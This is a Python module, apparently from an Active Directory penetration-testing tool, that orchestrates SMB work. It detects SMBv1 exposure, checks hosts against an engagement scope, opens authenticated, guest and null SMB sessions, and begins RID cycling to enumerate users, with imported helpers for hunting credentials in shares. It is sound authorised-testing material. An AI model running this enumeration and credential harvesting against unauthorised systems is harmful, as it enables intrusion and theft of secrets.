"""SMB CLI orchestration helpers.

This module extracts SMB-related orchestration logic out of the monolithic
`adscan.py` so it can be reused by future UX layers while keeping runtime
behaviour stable for the current CLI.

Note: This module handles SMB enumeration and operations. For credential
extraction operations (dumps), see `dumps.py`.
"""

from __future__ import annotations

from adscan_core import prompt_events as _prompt_events

from adscan_core.async_bridge import run_async_sync, run_on_new_loop
from adscan_core.scan_policy import settings as policy_settings
from adscan_core.scan_control import scan_control
from adscan_core.scan_control.fanout import SweepCoverage
from adscan_internal.services.engagement_scope import (
    Contact,
    partition_targets_in_scope,
    require_host_in_scope,
)
from adscan_internal.services.engagement_scope_targets import (
    host_contact_gate,
    prepare_targets_for_scope,
)
from adscan_internal.services.sweep_stop import (
    announce_not_checked,
    finish_sweep_step,
    note_outside_scope,
    stop_ends_operation,
    sweep_step,
)

from typing import Any, Callable
from collections import Counter
from datetime import datetime, timedelta, timezone
from pathlib import Path
import os
import re
import threading
import traceback
import shutil
import rich
from rich.panel import Panel
from rich.prompt import Confirm, Prompt
from rich.table import Table
from rich.text import Text

from adscan_internal import (
    print_error,
    print_error_debug,
    print_exception,
    print_info,
    print_info_debug,
    print_info_verbose,
    print_panel,
    print_operation_header,
    print_success,
    print_warning,
    print_warning_debug,
    telemetry,
)
from adscan_internal.reporting_compat import handle_optional_report_service_exception
from adscan_internal.integrations.impacket.runner import (
    RunCommandAdapter,
    run_raw_impacket_command,
)
from adscan_internal.integrations.netexec.parsers import (
    parse_smb_user_descriptions,
)
from adscan_internal.text_utils import strip_ansi_codes
from adscan_internal.interaction import is_non_interactive
from adscan_internal.cli.target_scope_warning import (
    confirm_large_target_scope,
)
from adscan_internal.cli.ntlm_hash_finding_flow import (
    render_ntlm_hash_findings_flow,
)
from adscan_internal.cli.scan_outcome_flow import (
    artifact_records_extracted_nothing,
    collect_loot_file_preview,
    persist_artifact_processing_report as _persist_artifact_processing_report,
    render_artifact_processing_summary as _render_artifact_processing_summary,
    render_files_of_concern_panel,
    render_no_extracted_findings_preview,
    render_ranked_findings_panel,
)
from adscan_internal.rich_output import (
    BRAND_COLORS,
    mark_sensitive,
    print_panel_with_table,
    questionary_ordered_selection,
)
from adscan_internal.services.smb_guest_auth_service import (
    authorize_smb_guest_identity,
    build_smb_guest_config,
    is_guest_sign_in_request,
    resolve_smb_guest_username,
)
from adscan_internal.services.secret_review_service import (
    SECRET_REVIEW_PROFILE_FILESYSTEM_DOC,
    SECRET_REVIEW_PROFILE_FILESYSTEM_TEXT,
    SecretReviewService,
)
from adscan_internal.services.smb_exclusion_policy import (
    filter_share_map_by_global_smb_exclusions,
    filter_shares_by_global_smb_exclusions,
    is_globally_excluded_smb_share,
    is_globally_excluded_smb_relative_path,
    prune_excluded_walk_dirs,
)
from adscan_internal.services.smb_sensitive_file_policy import (
    SMB_SENSITIVE_FILE_PROFILE_TEXT_ONLY,  # noqa: F401  re-exported for consumers/tests
    SMB_SENSITIVE_BENCHMARK_SCOPE_ALL_SUPPORTED,
    SMB_SENSITIVE_BENCHMARK_SCOPE_BINARY_ONLY,
    SMB_SENSITIVE_BENCHMARK_SCOPE_DOCUMENTS_DEPTH_EXPERIMENTAL,
    SMB_SENSITIVE_BENCHMARK_SCOPE_TEXT_ONLY,
    MEMORY_DUMP_MAX_MB_ENV,
    SMB_SENSITIVE_SCAN_PHASE_DOCUMENT_CREDENTIALS,
    SMB_SENSITIVE_SCAN_PHASE_HEAVY_ARTIFACTS,
    SMB_SENSITIVE_SCAN_PHASE_TEXT_CREDENTIALS,
    get_production_sensitive_scan_phase_sequence,
    get_sensitive_phase_definition,
    get_sensitive_phase_extensions,
    get_sensitive_phase_max_file_size_bytes,
    get_sensitive_file_extensions,
    resolve_memory_dump_max_bytes,
)
from adscan_internal.services.share_document_readability import (
    UNREAD_DAMAGED,
    UNREAD_PROTECTED,
    announce_unread_documents,
    assess_copied_documents,
    office_recovery_hooks,
    record_unread_documents,
    recover_protected_documents,
    settle_inline_document_cracks,
)
from adscan_internal.services.share_content_retention import (
    RetentionResult,
    ShareContentBudget,
    announce_budget_reached,
    discard_analysed_copy,
    record_share_content_outcome,
    resolve_download_budget_bytes,
    retain_reviewed_content,
    retention_plan_for_shell,
    split_artifact_records,
)
from adscan_internal.services.loot_credential_analysis_service import (
    ENGINE_AI as _SMB_LOOT_ANALYSIS_ENGINE_AI,
    ENGINE_BOTH as _SMB_LOOT_ANALYSIS_ENGINE_BOTH,
    ENGINE_SECRET_REVIEW as _SMB_LOOT_ANALYSIS_ENGINE_SECRET_REVIEW,
    merge_grouped_credential_findings as _merge_grouped_credential_findings,
    run_loot_credential_analysis,
    select_loot_credential_analysis_engine as _select_loot_credential_analysis_engine,
)
from adscan_internal.services.smb_sensitive_phase_orchestration_service import (
    run_staged_smb_sensitive_scan as _run_staged_smb_sensitive_scan,
    should_continue_with_deeper_sensitive_scan as _service_should_continue_with_deeper_sensitive_scan,
    should_continue_with_heavy_artifact_analysis as _service_should_continue_with_heavy_artifact_analysis,
    should_run_credential_phase as _service_should_run_credential_phase,
    should_skip_sensitive_scan_prompt_for_ctf_pwned as _service_should_skip_sensitive_scan_prompt_for_ctf_pwned,
)
from adscan_internal.services.spidering_service import ArtifactProcessingRecord
from adscan_internal.workspaces.computers import (
    count_target_file_entries,
    consume_service_targeting_fallback_notice,
    ensure_enabled_computer_ip_file,
    load_target_entries,
    resolve_domain_service_scope_preference,
    resolve_domain_service_target_file,
)
from adscan_internal.workspaces.subpaths import domain_path, domain_relpath
from adscan_core.output import print_empty_state
from adscan_internal.cli.smb_shares_view import SharesViewMode, run_native_shares_view

_SMB_HOST_IDENTITY_RE = re.compile(
    r"^\s*SMB\s+(?P<ip>\d{1,3}(?:\.\d{1,3}){3})\s+\d+\s+(?P<hostname>\S+)\s+"
)
_SMB_BANNER_FIELD_RE = re.compile(r"\(([^:()]+):([^)]+)\)")
_SMB_GUEST_SESSION_RE = re.compile(
    r"^\s*SMB\s+(?P<ip>\d{1,3}(?:\.\d{1,3}){3})\s+\d+\s+(?P<hostname>\S+)\s+"
    r"\[\+\].*\(\s*Guest\s*\)",
    re.IGNORECASE,
)
_SMB_TARGET_SCOPE_WARNING_THRESHOLD = 2048
_SMB_MAPPING_MODE_AUTO = "auto"
_SMB_MAPPING_MODE_REFRESH = "refresh"
_SMB_MAPPING_MODE_REUSE = "reuse"
_VALID_SMB_MAPPING_MODES = {
    _SMB_MAPPING_MODE_AUTO,
    _SMB_MAPPING_MODE_REFRESH,
    _SMB_MAPPING_MODE_REUSE,
}
_SMB_RCLONE_MAPPING_CACHE_MAX_AGE_AUDIT = timedelta(hours=4)


def parse_smbv1_banner_output(output: str) -> dict[str, object]:
    """Parse SMB banner lines to identify hosts with SMBv1 enabled."""
    normalized = strip_ansi_codes(output or "").strip()
    if not normalized:
        return {}

    entries: list[dict[str, str]] = []
    all_hosts: list[str] = []
    smbv1_hosts: list[str] = []
    seen_all: set[str] = set()
    seen_smbv1: set[str] = set()

    for raw_line in normalized.splitlines():
        line = raw_line.strip()
        if not line or "(smbv1:" not in line.lower():
            continue

        match = _SMB_HOST_IDENTITY_RE.match(line)
        if not match:
            continue

        ip = match.group("ip")
        hostname = match.group("hostname")
        field_map: dict[str, str] = {}
        for field_match in _SMB_BANNER_FIELD_RE.finditer(line):
            key = str(field_match.group(1) or "").strip().lower()
            value = str(field_match.group(2) or "").strip()
            if key:
                field_map[key] = value

        smbv1_value = field_map.get("smbv1")
        signing_value = field_map.get("signing")
        null_auth_value = field_map.get("null auth")
        host_label = hostname or ip

        entry = {
            "host": host_label,
            "ip": ip,
            "hostname": hostname,
            "smbv1": str(smbv1_value or ""),
            "signing": str(signing_value or ""),
            "null_auth": str(null_auth_value or ""),
            "raw_line": line,
        }
        entries.append(entry)

        host_key = host_label.lower()
        if host_key not in seen_all:
            seen_all.add(host_key)
            all_hosts.append(host_label)

        if (
            str(smbv1_value or "").strip().lower() == "true"
            and host_key not in seen_smbv1
        ):
            seen_smbv1.add(host_key)
            smbv1_hosts.append(host_label)

    return {
        "raw_output": normalized,
        "count": len(smbv1_hosts),
        "all_hosts": all_hosts,
        "hosts": smbv1_hosts,
        "entries": entries,
    }


def _render_smbv1_summary(domain: str, summary: dict[str, object]) -> None:
    """Render a premium SMBv1 exposure summary."""
    all_hosts = (
        summary.get("all_computers")
        if isinstance(summary.get("all_computers"), list)
        else []
    )
    dc_hosts = summary.get("dcs") if isinstance(summary.get("dcs"), list) else []
    non_dc_hosts = (
        summary.get("non_dcs") if isinstance(summary.get("non_dcs"), list) else []
    )

    assessment = "No SMBv1 exposure detected"
    if dc_hosts:
        assessment = "Critical: SMBv1 enabled on Domain Controllers"
    elif non_dc_hosts:
        assessment = "Risky: SMBv1 enabled on domain hosts"

    print_panel(
        (
            f"Domain: {mark_sensitive(domain, 'domain')}\n"
            f"Hosts evaluated: {len(all_hosts)}\n"
            f"Hosts with SMBv1 enabled: {len(dc_hosts) + len(non_dc_hosts)}\n"
            f"Domain Controllers with SMBv1: {len(dc_hosts)}\n"
            f"Non-DC hosts with SMBv1: {len(non_dc_hosts)}\n"
            f"Assessment: {assessment}"
        ),
        title="SMBv1 Exposure Posture",
    )

    if not (dc_hosts or non_dc_hosts):
        return

    table = Table(show_header=True, header_style=f"bold {BRAND_COLORS['info']}")
    table.add_column("Segment")
    table.add_column("Count", justify="right")
    table.add_column("Sample")
    table.add_row(
        "Domain Controllers",
        str(len(dc_hosts)),
        ", ".join(mark_sensitive(host, "host") for host in dc_hosts[:5]) or "None",
    )
    table.add_row(
        "Non-DC Hosts",
        str(len(non_dc_hosts)),
        ", ".join(mark_sensitive(host, "host") for host in non_dc_hosts[:5]) or "None",
    )
    print_panel_with_table(
        table,
        title="Hosts with SMBv1 Enabled",
        border_style=BRAND_COLORS["warning"]
        if dc_hosts or non_dc_hosts
        else BRAND_COLORS["info"],
    )


def _record_smbv1_finding(
    shell: Any, *, domain: str, parsed: dict[str, object], smbv1_hosts: list[str]
) -> None:
    """Persist the SMBv1 posture of one domain into the technical report.

    ``smbv1_hosts`` is the audit's verdict — the hosts that ACCEPTED the SMBv1
    dialect — and is passed explicitly rather than read back out of ``parsed``.
    The summary's ``all_computers`` is every host the audit PROBED (what the
    console panel counts), so reading the verdict out of it would name hosts the
    audit had just cleared; an earlier lookup of a ``"hosts"`` key that the
    summary never carried made the verdict permanently negative instead.

    An empty list is a real, reportable result: the recorder routes it to the
    Control Coverage evidence as verified-clear rather than to a finding.

    Args:
        shell: Shell carrying the workspace/report context.
        domain: Domain the audit covered.
        parsed: The audit summary (probed hosts, DC/non-DC split, counts).
        smbv1_hosts: Hosts that accepted SMBv1; empty when none did.
    """
    if not parsed:
        return

    try:
        from adscan_core.reporting.technical_report import record_technical_finding

        artifact_path = domain_relpath(shell.domains_dir, domain, "smb", "smbv1.log")
        details = dict(parsed)
        # ``hosts`` is the conventional container the affected-asset composer
        # reads, so the finding names the hosts it is actually about.
        details["hosts"] = list(smbv1_hosts)
        record_technical_finding(
            shell,
            domain,
            key="smbv1_enabled",
            value=bool(smbv1_hosts),
            details=details,
            evidence=[
                {
                    "type": "artifact",
                    "summary": "SMB dialect negotiation output with SMBv1 posture",
                    "artifact_path": artifact_path,
                }
            ],
        )
    except Exception as exc:  # pragma: no cover
        if not handle_optional_report_service_exception(
            exc,
            action="Technical finding sync",
            debug_printer=print_warning_debug,
            prefix="[smbv1]",
        ):
            telemetry.capture_exception(exc)
            print_exception(exception=exc)
            print_warning_debug(
                f"[smbv1] Failed to persist technical finding: {type(exc).__name__}: {exc}"
            )


def _is_globally_excluded_mapping_share(share_name: str) -> bool:
    """Return True when share is excluded by global SMB mapping policy."""
    return is_globally_excluded_smb_share(share_name)


def _filter_shares_by_global_mapping_exclusions(shares: list[str]) -> list[str]:
    """Filter share names according to global SMB mapping exclusions."""
    return filter_shares_by_global_smb_exclusions(shares)


def _filter_share_map_by_global_mapping_exclusions(
    share_map: dict[str, dict[str, str]] | None,
) -> dict[str, dict[str, str]] | None:
    """Filter host/share permissions map according to global mapping exclusions."""
    return filter_share_map_by_global_smb_exclusions(share_map)


#: Engagement-scope surface of every share read, mapping and download.
_SHARE_SCOPE_SURFACE = "smb_share_hunt"


def _smb_hosts_in_scope(
    shell: Any,
    hosts: Any,
    *,
    domain: str | None,
    surface: str,
    what: str,
    coverage: SweepCoverage | None = None,
) -> list[str]:
    """The hosts of a multi-host SMB operation the engagement scope allows.

    One partition per operation, asked BEFORE any pre-flight probe: a host the
    scope excludes gets no packet, and the scope SSOT tells the operator once
    ("... skipped N hosts excluded by the engagement scope"). The purpose is the
    ordinary host purpose, so a domain controller kept to directory reads is
    left out of host work too.
    """
    named = [str(host).strip() for host in (hosts or []) if str(host or "").strip()]
    scope_domain = str(domain or "").strip() or None
    # The hosts arrive as names or addresses: the session is told about the
    # whole list once, then judges it (a verdict looks nothing up).
    prepare_targets_for_scope(shell, named, domain=scope_domain)
    scope = partition_targets_in_scope(
        shell,
        named,
        surface=surface,
        what=what,
        domain=scope_domain,
    )
    note_outside_scope(coverage, scope.refused_items)
    return list(scope.allowed)


def _without_held_hosts(hosts: list[str], gate: Any) -> list[str]:
    """``hosts`` minus the ones the per-host scope gate kept out during the fan-out.

    They were not contacted, so nothing is recorded for them: not "offline",
    not "no access", not a negative result.
    """
    held = {str(host).strip().lower() for host in gate.held}
    if not held:
        return hosts
    return [host for host in hosts if str(host).strip().lower() not in held]


def pdc_share_host_in_scope(shell: Any, domain: str, *, surface: str, what: str) -> bool:
    """Scope gate of a share operation that defaults to the domain's PDC.

    The live share view connects to the PDC when no host is named. Listing and
    reading a host's shares is host work, so the purpose is the ordinary host
    purpose. True when there is no recorded PDC to judge (nothing to contact).
    """
    domain_data = (getattr(shell, "domains_data", None) or {}).get(domain, {}) or {}
    fqdn = str(domain_data.get("pdc_hostname_fqdn") or "").strip()
    short = str(domain_data.get("pdc_hostname") or "").strip()
    address = str(domain_data.get("pdc") or "").strip()
    host = fqdn or (f"{short}.{domain}" if short and "." not in short else short) or address
    if not host:
        return True
    prepare_targets_for_scope(shell, [host], address=lambda _host: address, domain=domain or None)
    return require_host_in_scope(
        shell,
        host=host,
        connect_address=address or None,
        surface=surface,
        what=what,
        domain=str(domain or "").strip() or None,
    )


def _share_targets_in_scope(
    shell: Any,
    *,
    domain: str | None,
    hosts: list[str] | None,
    share_map: dict[str, dict[str, str]] | None,
    what: str,
) -> tuple[list[str], dict[str, dict[str, str]] | None]:
    """A share operation's hosts and host->shares map, narrowed to the scope.

    Both are filtered with ONE partition (one operator line), so the hosts list
    and the map can never disagree about an excluded host. Every target the
    share reader is handed is built from the result.
    """
    map_hosts = list(share_map.keys()) if isinstance(share_map, dict) else []
    candidates = list(
        dict.fromkeys(
            str(host).strip() for host in [*(hosts or []), *map_hosts] if str(host or "").strip()
        )
    )
    allowed = {
        host.lower()
        for host in _smb_hosts_in_scope(
            shell, candidates, domain=domain, surface=_SHARE_SCOPE_SURFACE, what=what
        )
    }
    kept_hosts = [host for host in (hosts or []) if str(host or "").strip().lower() in allowed]
    kept_map = share_map
    if isinstance(share_map, dict):
        kept_map = {
            host: shares
            for host, shares in share_map.items()
            if str(host or "").strip().lower() in allowed
        }
    return kept_hosts, kept_map


def _unique_casefold_sorted(values: list[str]) -> list[str]:
    """Return a deterministic, case-insensitive normalized list of strings."""
    normalized = {
        str(value).strip().casefold() for value in values if str(value).strip()
    }
    return sorted(normalized)


def _normalize_host_share_permissions(
    share_map: dict[str, dict[str, str]] | None,
) -> dict[str, dict[str, str]]:
    """Normalize one host/share permission map for stable cache comparisons."""
    normalized: dict[str, dict[str, str]] = {}
    for host_name, share_permissions in dict(share_map or {}).items():
        normalized_host = str(host_name or "").strip().casefold()
        if not normalized_host or not isinstance(share_permissions, dict):
            continue
        for share_name, permission in share_permissions.items():
            normalized_share = str(share_name or "").strip().casefold()
            normalized_permission = str(permission or "").strip()
            if not normalized_share or not normalized_permission:
                continue
            normalized.setdefault(normalized_host, {})[normalized_share] = (
                normalized_permission
            )
    return normalized


def _build_smb_rclone_mapping_cache_metadata(
    *,
    domain: str,
    username: str,
    hosts: list[str],
    shares: list[str],
    share_map: dict[str, dict[str, str]] | None = None,
) -> dict[str, object]:
    """Build one stable SMB rclone mapping cache metadata snapshot."""
    return {
        "domain": str(domain or "").strip().casefold(),
        "principal": f"{domain}\\{username}".strip().casefold(),
        "requested_hosts": _unique_casefold_sorted(hosts),
        "requested_shares": _unique_casefold_sorted(shares),
        "host_share_permissions": _normalize_host_share_permissions(share_map),
    }


def _parse_smb_cache_timestamp(value: str) -> datetime | None:
    """Parse one persisted SMB cache timestamp into UTC."""
    normalized = str(value or "").strip()
    if not normalized:
        return None
    try:
        parsed = datetime.fromisoformat(normalized)
    except ValueError:
        return None
    if parsed.tzinfo is None:
        return parsed.replace(tzinfo=timezone.utc)
    return parsed.astimezone(timezone.utc)


def _resolve_smb_mapping_cache_age_seconds(timestamp: str) -> float | None:
    """Resolve cache age in seconds from a wall-clock timestamp string.

    Kept for call-sites that don't have a manifest path (mapping cache).
    For phase caches where the manifest path is available, prefer
    ``resolve_loot_cache_age_seconds(manifest_path)`` which uses
    ``os.path.getmtime`` and is immune to Kerberos clock-sync jumps.
    """
    parsed = _parse_smb_cache_timestamp(timestamp)
    if parsed is None:
        return None
    return max(0.0, (datetime.now(timezone.utc) - parsed).total_seconds())


def _resolve_smb_mapping_mode(shell: Any) -> str:
    """Resolve the SMB mapping cache policy override for one workflow run."""
    shell_override = (
        str(getattr(shell, "smb_mapping_cache_mode", "") or "").strip().lower()
    )
    if shell_override in _VALID_SMB_MAPPING_MODES:
        return shell_override
    env_override = (
        str(os.environ.get("ADSCAN_SMB_MAPPING_MODE", "") or "").strip().lower()
    )
    if env_override in _VALID_SMB_MAPPING_MODES:
        return env_override
    return _SMB_MAPPING_MODE_AUTO


def _is_dev_cache_selection_mode(shell: Any) -> bool:
    """Return True when dev mode should surface explicit cache reuse UX."""
    session_env = str(os.getenv("ADSCAN_SESSION_ENV", "") or "").strip().lower()
    shell_env = str(getattr(shell, "session_env", "") or "").strip().lower()
    return session_env == "dev" or shell_env == "dev"


def _select_dev_cache_action(
    *,
    shell: Any,
    title: str,
    summary_lines: list[str],
) -> str:
    """Ask one explicit cache action in dev mode when interactive selectors exist."""
    if not _is_dev_cache_selection_mode(shell):
        return "auto"
    selector = getattr(shell, "_questionary_select", None)
    if not callable(selector):
        print_info_debug(
            "Dev cache selection skipped because no interactive selector is available."
        )
        return "auto"
    prompt_title = title
    if summary_lines:
        prompt_title = f"{title}\n" + "\n".join(summary_lines)
    options = [
        "Reuse cached results (default)",
        "Refresh now",
    ]
    selected_idx = _prompt_events.ask_as("smb.select_dev_cache_action", selector)(prompt_title, options, default_idx=0)
    if selected_idx is None:
        return "auto"
    if selected_idx == 1:
        return "refresh"
    return "reuse"


def _count_smb_mapping_file_entries(
    *,
    cache_payload: dict[str, object],
    hosts: list[str],
    shares: list[str],
    share_map: dict[str, dict[str, str]] | None = None,
) -> int:
    """Count file entries relevant to the current SMB mapping scope."""
    hosts_bucket = dict(cache_payload.get("hosts") or {})
    requested_hosts = set(_unique_casefold_sorted(hosts))
    requested_shares = set(_unique_casefold_sorted(shares))
    normalized_share_map = _normalize_host_share_permissions(share_map)
    total_entries = 0

    for host_name, host_entry in hosts_bucket.items():
        normalized_host = str(host_name or "").strip().casefold()
        if requested_hosts and normalized_host not in requested_hosts:
            continue
        if not isinstance(host_entry, dict):
            continue
        shares_bucket = dict(host_entry.get("shares") or {})
        allowed_host_shares = set(normalized_share_map.get(normalized_host, {}))
        for share_name, share_entry in shares_bucket.items():
            normalized_share = str(share_name or "").strip().casefold()
            if requested_shares and normalized_share not in requested_shares:
                continue
            if allowed_host_shares and normalized_share not in allowed_host_shares:
                continue
            if not isinstance(share_entry, dict):
                continue
            files_bucket = dict(share_entry.get("files") or {})
            total_entries += len(files_bucket)
    return total_entries


def _is_smb_rclone_mapping_cache_compatible(
    *,
    cache_payload: dict[str, object],
    expected_metadata: dict[str, object],
) -> tuple[bool, str, str | None]:
    """Validate whether one persisted SMB rclone mapping can be reused safely."""
    schema_version = int(cache_payload.get("schema_version") or 0)
    if schema_version != 1:
        return False, "schema version mismatch", None
    cached_domain = str(cache_payload.get("domain") or "").strip().casefold()
    if cached_domain != str(expected_metadata.get("domain") or "").strip().casefold():
        return False, "domain mismatch", None

    principal_key = str(expected_metadata.get("principal") or "").strip()
    principals_bucket = dict(cache_payload.get("principals") or {})
    matched_principal_key = next(
        (
            cached_key
            for cached_key in principals_bucket
            if str(cached_key or "").strip().casefold() == principal_key
        ),
        None,
    )
    if not matched_principal_key:
        return False, "principal not found", None
    principal_bucket = principals_bucket.get(matched_principal_key)
    if not isinstance(principal_bucket, dict):
        return False, "principal bucket missing", None

    expected_hosts = list(expected_metadata.get("requested_hosts") or [])
    expected_shares = list(expected_metadata.get("requested_shares") or [])
    cached_runs = list(cache_payload.get("runs") or [])
    matching_run: dict[str, object] | None = None
    for run_entry in reversed(cached_runs):
        if not isinstance(run_entry, dict):
            continue
        cached_principal = str(run_entry.get("principal") or "").strip().casefold()
        if cached_principal != principal_key:
            continue
        if (
            _unique_casefold_sorted(list(run_entry.get("requested_hosts") or []))
            != expected_hosts
        ):
            continue
        if (
            _unique_casefold_sorted(list(run_entry.get("requested_shares") or []))
            != expected_shares
        ):
            continue
        matching_run = run_entry
        break
    if matching_run is None:
        return False, "no matching run metadata", None

    cached_permissions = _normalize_host_share_permissions(
        principal_bucket.get("host_share_permissions")
        if isinstance(principal_bucket.get("host_share_permissions"), dict)
        else {}
    )
    expected_permissions = dict(expected_metadata.get("host_share_permissions") or {})
    for host_name, share_permissions in expected_permissions.items():
        cached_host_permissions = cached_permissions.get(
            str(host_name or "").strip().casefold(), {}
        )
        for share_name, permission in dict(share_permissions).items():
            cached_permission = cached_host_permissions.get(
                str(share_name or "").strip().casefold()
            )
            if cached_permission != str(permission or "").strip():
                return False, "host/share permission mismatch", None

    hosts_bucket = dict(cache_payload.get("hosts") or {})
    if expected_permissions:
        for host_name, share_permissions in expected_permissions.items():
            matched_host_key = next(
                (
                    cached_host
                    for cached_host in hosts_bucket
                    if str(cached_host or "").strip().casefold()
                    == str(host_name or "").strip().casefold()
                ),
                None,
            )
            if not matched_host_key:
                return False, "expected host missing from mapping", None
            host_entry = hosts_bucket.get(matched_host_key)
            if not isinstance(host_entry, dict):
                return False, "expected host entry missing", None
            shares_bucket = dict(host_entry.get("shares") or {})
            for share_name in dict(share_permissions):
                share_exists = any(
                    str(cached_share or "").strip().casefold()
                    == str(share_name or "").strip().casefold()
                    for cached_share in shares_bucket
                )
                if not share_exists:
                    return False, "expected share missing from mapping", None

    cache_timestamp = (
        str(
            matching_run.get("timestamp") or cache_payload.get("updated_at") or ""
        ).strip()
        or None
    )
    return True, "compatible", cache_timestamp


def _resolve_smb_rclone_phase_cache_paths(
    shell: Any,
    *,
    domain: str,
    username: str,
    phase: str,
) -> dict[str, str]:
    """Resolve stable cache paths for one SMB rclone deterministic phase."""
    workspace_cwd = shell._get_workspace_cwd()
    cache_root_abs = domain_path(
        workspace_cwd,
        shell.domains_dir,
        domain,
        shell.smb_dir,
        "rclone",
        "cache",
        _slugify_token(username),
        phase,
    )
    return {
        "cache_root_abs": cache_root_abs,
        "cache_root_rel": domain_relpath(
            shell.domains_dir,
            domain,
            shell.smb_dir,
            "rclone",
            "cache",
            _slugify_token(username),
            phase,
        ),
        "loot_dir": os.path.join(cache_root_abs, "loot"),
        "manifest_path": os.path.join(cache_root_abs, "phase_cache_manifest.json"),
    }


def _resolve_smb_loot_ai_history_path(
    shell: Any,
    *,
    domain: str,
    username: str,
    phase: str,
    backend: str,
) -> str:
    """Resolve one persistent history file for SMB loot-path AI analysis."""
    workspace_cwd = shell._get_workspace_cwd()
    return domain_path(
        workspace_cwd,
        shell.domains_dir,
        domain,
        shell.smb_dir,
        backend,
        "ai_history",
        _slugify_token(username),
        phase,
        "analysis_history.json",
    )


def _deserialize_cached_artifact_records(
    payload: list[dict[str, Any]] | None,
) -> list[ArtifactProcessingRecord]:
    """Restore serialized artifact cache payloads into record objects."""
    records: list[ArtifactProcessingRecord] = []
    for item in list(payload or []):
        if not isinstance(item, dict):
            continue
        records.append(
            ArtifactProcessingRecord(
                path=str(item.get("path", "") or "").strip(),
                filename=str(item.get("filename", "") or "").strip(),
                artifact_type=str(item.get("artifact_type", "") or "").strip(),
                status=str(item.get("status", "") or "").strip(),
                note=str(item.get("note", "") or "").strip(),
                manual_review=bool(item.get("manual_review", False)),
                details=dict(item.get("details") or {}),
            )
        )
    return records


def _has_any_accepted_share_session(output: str) -> bool:
    """Return True when share enumeration shows at least one accepted session.

    NetExec share scans can contain mixed outcomes across hosts in the same run.
    We only want a global "sessions not accepted" error when every host fails.
    """
    if not output:
        return False

    for raw_line in output.splitlines():
        line = strip_ansi_codes(raw_line or "").strip()
        if not line:
            continue
        lowered = line.lower()

        if "enumerated shares" in lowered:
            return True

        if "[+]" in line and (
            "(guest)" in lowered
            or "(pwn3d" in lowered
            or " status_success" in lowered
            or " no password" in lowered
        ):
            return True

    return False


# ---------------------------------------------------------------------------
# Native SMB connection builders — used by the migrated SMB orchestrators
# below (descriptions, null user enum, GPP, RID cycling). Wraps
# ``smb_machine_with_fallback`` so NTLM->Kerberos fallback is preserved on
# hardened DCs, and adds an explicit "null/guest" path that mirrors the
# anonymous NTLMSSP flag dance from ``unauth_probe_service``.
# ---------------------------------------------------------------------------


def _smb_config_for_auth(shell: Any, domain: str):
    """Build an SMBConfig for the stored domain credentials, or None."""
    from adscan_internal.models.domain import resolve_dns_server
    from adscan_internal.services.smb_transport import SMBConfig

    domain_data = shell.domains_data.get(domain, {}) or {}
    auth_state = str(domain_data.get("auth") or "unauth").strip().lower()
    if auth_state not in ("auth", "pwned"):
        return None

    username = str(domain_data.get("username") or "").strip()
    password = str(domain_data.get("password") or "").strip()
    if not username or not password:
        return None

    nt_hash = password if shell.is_hash(password) else None
    plain_password = None if nt_hash else password

    pdc_ip = str(domain_data.get("pdc") or "").strip()
    pdc_hostname = str(domain_data.get("pdc_hostname") or "").strip() or None

    # Split-DC/DNS (issue #15): resolve the target host via the separate AD DNS
    # server when one is configured; None -> the DC resolves (byte-identical).
    return SMBConfig(
        target_ip=pdc_ip,
        target_hostname=pdc_hostname,
        domain=domain,
        username=username,
        password=plain_password,
        nt_hash=nt_hash,
        auth_domain=domain,
        kdc_ip=pdc_ip,
        dns_server=resolve_dns_server(domain_data),
        timeout=30,
    )


def _smb_config_for_guest(shell: Any, domain: str):
    """Build the guest-session SMBConfig against the domain's PDC (RID cycling)."""
    from adscan_internal.models.domain import resolve_dns_server

    domain_data = shell.domains_data.get(domain, {}) or {}
    pdc_ip = str(domain_data.get("pdc") or "").strip()
    pdc_hostname = str(domain_data.get("pdc_hostname") or "").strip() or None
    # Split-DC/DNS (issue #15): resolve via the separate AD DNS server when set.
    return build_smb_guest_config(
        shell,
        domain=domain,
        target_ip=pdc_ip,
        target_hostname=pdc_hostname,
        dns_server=resolve_dns_server(domain_data),
        timeout=30,
    )


async def _open_native_smb_for_auth_or_null(shell: Any, domain: str):
    """Return an async context manager that yields a logged-in SMBMachine.

    Uses authenticated creds when available (with NTLM->Kerberos fallback),
    otherwise opens a null SMB session via the validated helper from
    ``unauth_enrichment_service``.
    """
    from contextlib import asynccontextmanager

    from adscan_internal.services.smb_transport import smb_machine_with_fallback

    cfg = _smb_config_for_auth(shell, domain)
    if cfg is not None:
        return smb_machine_with_fallback(cfg)

    from adscan_internal.services.unauth_enrichment_service import (
        _open_null_smb_connection,
    )

    @asynccontextmanager
    async def _null_machine():
        from aiosmb.commons.interfaces.machine import SMBMachine

        domain_data = shell.domains_data.get(domain, {}) or {}
        target = str(domain_data.get("pdc") or "").strip()
        connection = await _open_null_smb_connection(target, 30)
        async with connection:
            _, login_err = await connection.login()
            if login_err is not None:
                raise login_err
            machine = SMBMachine(connection)
            async with machine:
                yield machine

    return _null_machine()


def _format_descriptions_as_netexec(*, pdc: str, domain_label: str, users: list) -> str:
    """Synthesise a NetExec ``smb --users`` text block from native SAMR records."""
    lines: list[str] = []
    lines.append(
        f"SMB         {pdc:<16} 445    DC               [+] {domain_label}\\Guest:"
    )
    lines.append(
        f"SMB         {pdc:<16} 445    DC               -Username-                     -Last PW Set-       -BadPW- -Description-"
    )
    for u in users:
        username = getattr(u, "username", "") or ""
        description = (
            getattr(u, "description", "")
            or getattr(u, "comment", "")
            or getattr(u, "full_name", "")
            or ""
        )
        lines.append(
            f"SMB         {pdc:<16} 445    DC               {username:<30} <never>             0       {description}"
        )
    lines.append(
        f"SMB         {pdc:<16} 445    DC               [*] Enumerated {len(users)} local users: {domain_label}"
    )
    return "\n".join(lines) + "\n"


def execute_smb_rid_cycling(
    shell: Any, *, domain: str, rid_max: int = 2000, local_auth: bool = False
) -> None:
    """Execute RID cycling natively via LSARPC and store discovered usernames.

    Uses a native aiosmb SMB connection +
    :func:`native_lsarpc_service.rid_cycle_via`. ``rid_max`` is the upper RID
    of the initial sweep; ``local_auth`` selects the local-account retry path.

    Behaviour preserved from the netexec path:
      * On any successful translation, the user list is written to
        ``users.txt`` and ``domains_data[domain]["auth"]`` is promoted to
        ``"guest"`` (mirroring the historical "guest session sufficed for
        RID cycling" signal).
      * If the initial 0..max sweep produced users, a second sweep up to
        RID 10000 is launched to capture longer user spaces.
      * Retry with ``--local-auth`` is preserved when the initial attempt
        is denied at the SMB layer (mirrors the legacy
        STATUS_NO_LOGON_SERVERS retry).
    """

    from adscan_internal.services.native_lsarpc_service import (
        SID_TYPE_USER,
